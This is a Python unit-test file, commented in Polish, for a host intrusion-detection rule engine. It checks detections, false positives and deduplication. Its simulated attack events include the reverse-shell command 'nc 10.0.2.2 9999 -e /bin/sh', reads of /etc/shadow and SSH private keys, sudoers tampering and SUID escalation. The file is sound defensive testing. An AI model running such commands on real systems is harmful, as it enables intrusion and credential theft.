#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Testy jednostkowe i integracyjne dla modułu analyzer.py oraz reguł config/rules.yaml.
Uruchomienie:
    python3 -m unittest discover -s tests -v
"""

from __future__ import annotations

import os
import subprocess
import sys
import tempfile
import unittest

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT_DIR not in sys.path:
    sys.path.insert(0, ROOT_DIR)

from src.analyzer import (  # noqa: E402
    RuleEngine,
    load_rules,
    parse_simple_rules_yaml,
)


class TestAnalyzerAndRules(unittest.TestCase):
    """Weryfikuje poprawność reguł detekcyjnych R001-R011, brak false-positives i deduplikację."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.rules_path = os.path.join(ROOT_DIR, "config", "rules.yaml")
        cls.sample_telemetry = os.path.join(ROOT_DIR, "tests", "sample_telemetry.jsonl")
        cls.rules = load_rules(cls.rules_path)

    def test_all_11_rules_loaded(self) -> None:
        """Sprawdza, czy wszystkie 11 reguł R001..R011 zostało poprawnie wczytanych."""
        rule_ids = [r.rule_id for r in self.rules]
        expected = [f"R{i:03d}" for i in range(1, 12)]
        self.assertEqual(rule_ids, expected)

    def test_builtin_yaml_parser_consistency(self) -> None:
        """Sprawdza spójność wbudowanego parsera YAML z plikiem config/rules.yaml."""
        with open(self.rules_path, "r", encoding="utf-8") as fh:
            raw_text = fh.read()
        parsed_builtin = parse_simple_rules_yaml(raw_text)
        self.assertEqual(len(parsed_builtin["rules"]), 11)
        try:
            import yaml  # type: ignore

            parsed_pyyaml = yaml.safe_load(raw_text)
            self.assertEqual(parsed_builtin, parsed_pyyaml)
        except ImportError:
            pass

    def test_benign_events_do_not_trigger_false_positives(self) -> None:
        """Legalne operacje systemowe nie powinny wywoływać fałszywych alarmów."""
        engine = RuleEngine(self.rules, dedup_window_sec=5.0)
        benign_events = [
            # Demony uwierzytelniania czytające /etc/shadow
            {"event": "openat", "uid": 0, "comm": "sshd", "pcomm": "systemd", "filename": "/etc/shadow", "access_mode": "READ"},
            {"event": "openat", "uid": 0, "comm": "sudo", "pcomm": "bash", "filename": "/etc/shadow", "access_mode": "READ"},
            # Zwykły odczyt /etc/passwd przez ls (tłumaczenie UID -> nazwa)
            {"event": "openat", "uid": 1000, "comm": "ls", "pcomm": "bash", "filename": "/etc/passwd", "access_mode": "READ"},
            # Klient OpenSSH czytający własny klucz prywatny
            {"event": "openat", "uid": 1000, "comm": "ssh", "pcomm": "bash", "filename": "/home/user/.ssh/id_ed25519", "access_mode": "READ"},
            # Legalna edycja sudoers przez visudo
            {"event": "openat", "uid": 0, "comm": "visudo", "pcomm": "sudo", "filename": "/etc/sudoers", "access_mode": "WRITE"},
            # Połączenie HTTPS z przeglądarki lub curl
            {"event": "connect", "uid": 1000, "comm": "curl", "pcomm": "bash", "dest_ip": "1.1.1.1", "dest_port": 443},
            # Zwykłe chmod 755 (bez bitu SUID/SGID)
            {"event": "chmod", "uid": 1000, "comm": "chmod", "pcomm": "bash", "filename": "/tmp/skrypt.sh", "chmod_mode": "00755", "suid_set": False},
            # Legalne wywołanie setuid(0) przez sudo
            {"event": "setuid", "uid": 1000, "comm": "sudo", "pcomm": "bash", "target_uid": 0},
        ]
        for ev in benign_events:
            alerts = engine.process_event(ev)
            self.assertEqual(alerts, [], f"Nieoczekiwany fałszywy alarm dla zdarzenia: {ev}")

    def test_each_attack_rule_triggers_expected_rule_id(self) -> None:
        """Każdy symulowany wektor ataku musi wywołać właściwą regułę R001..R011."""
        test_cases = [
            ("R001", {"event": "openat", "uid": 1000, "comm": "cat", "pcomm": "bash", "filename": "/etc/shadow", "access_mode": "READ"}),
            ("R002", {"event": "openat", "uid": 1000, "comm": "cat", "pcomm": "bash", "filename": "/home/anna/.ssh/id_rsa", "access_mode": "READ"}),
            ("R003", {"event": "openat", "uid": 1000, "comm": "python3", "pcomm": "bash", "filename": "/etc/sudoers", "access_mode": "WRITE"}),
            ("R004", {"event": "openat", "uid": 1000, "comm": "tee", "pcomm": "bash", "filename": "/home/anna/.ssh/authorized_keys", "access_mode": "WRITE"}),
            ("R005", {"event": "execve", "uid": 33, "comm": "bash", "pcomm": "nginx", "filename": "/bin/bash", "cmdline": "/bin/bash -i"}),
            ("R006", {"event": "execve", "uid": 1000, "comm": "nc", "pcomm": "bash", "filename": "/bin/nc", "cmdline": "nc 10.0.2.2 9999 -e /bin/sh"}),
            ("R007", {"event": "execve", "uid": 1000, "comm": "payload.elf", "pcomm": "bash", "filename": "/dev/shm/payload.elf", "cmdline": "/dev/shm/payload.elf"}),
            ("R008", {"event": "chmod", "uid": 0, "comm": "chmod", "pcomm": "bash", "filename": "/tmp/rootsh", "chmod_mode": "04755", "suid_set": True}),
            ("R009", {"event": "connect", "uid": 1000, "comm": "python3", "pcomm": "bash", "dest_ip": "10.0.0.5", "dest_port": 4444}),
            ("R010", {"event": "connect", "uid": 1000, "comm": "bash", "pcomm": "sshd", "dest_ip": "192.168.1.50", "dest_port": 8080}),
            ("R011", {"event": "setuid", "uid": 1000, "comm": "exploit", "pcomm": "bash", "target_uid": 0}),
        ]
        for expected_id, event in test_cases:
            engine = RuleEngine(self.rules, dedup_window_sec=5.0)
            alerts = engine.process_event(event)
            triggered_ids = [a["rule_id"] for a in alerts]
            self.assertIn(
                expected_id,
                triggered_ids,
                f"Reguła {expected_id} nie zadziałała dla zdarzenia: {event}",
            )

    def test_deduplication_window(self) -> None:
        """Powtarzające się identyczne zdarzenie w oknie 5s jest wyciszane, a po 5s zgłaszane ponownie."""
        engine = RuleEngine(self.rules, dedup_window_sec=5.0)
        ev = {"event": "openat", "pid": 4242, "uid": 1000, "comm": "cat", "pcomm": "bash", "filename": "/etc/shadow", "access_mode": "READ"}

        first = engine.process_event(ev, now_monotonic=100.0)
        second = engine.process_event(ev, now_monotonic=102.0)
        third = engine.process_event(ev, now_monotonic=106.0)

        self.assertEqual(len(first), 1)
        self.assertEqual(len(second), 0)
        self.assertEqual(len(third), 1)
        self.assertEqual(engine.alerts_suppressed, 1)

    def test_end_to_end_replay_pipeline(self) -> None:
        """Testuje pełny potok: collector.py --replay -> analyzer.py -> plik logów JSONL."""
        collector_script = os.path.join(ROOT_DIR, "src", "collector.py")
        analyzer_script = os.path.join(ROOT_DIR, "src", "analyzer.py")

        with tempfile.TemporaryDirectory() as tmp_dir:
            alert_log = os.path.join(tmp_dir, "alerts_test.jsonl")

            col_proc = subprocess.run(
                [sys.executable, collector_script, "--replay", self.sample_telemetry, "--replay-delay-ms", "0"],
                capture_output=True,
                text=True,
                encoding="utf-8",
                check=True,
            )
            ana_proc = subprocess.run(
                [
                    sys.executable,
                    analyzer_script,
                    "--rules",
                    self.rules_path,
                    "--log",
                    alert_log,
                    "--no-color",
                ],
                input=col_proc.stdout,
                capture_output=True,
                text=True,
                encoding="utf-8",
                check=True,
            )

            self.assertIn("[ALARM CRITICAL] [R001]", ana_proc.stdout)
            self.assertIn("[ALARM CRITICAL] [R010]", ana_proc.stdout)
            with open(alert_log, "r", encoding="utf-8") as fh:
                logged_lines = [ln for ln in fh.read().splitlines() if ln.strip()]
            # W sample_telemetry.jsonl wszystkie 11 reguł R001..R011 powinno wygenerować po 1 alarmie
            # (druga próba odczytu /etc/shadow przez PID 3101 zostaje wyciszona przez deduplikację).
            self.assertEqual(len(logged_lines), 11)


if __name__ == "__main__":
    unittest.main()
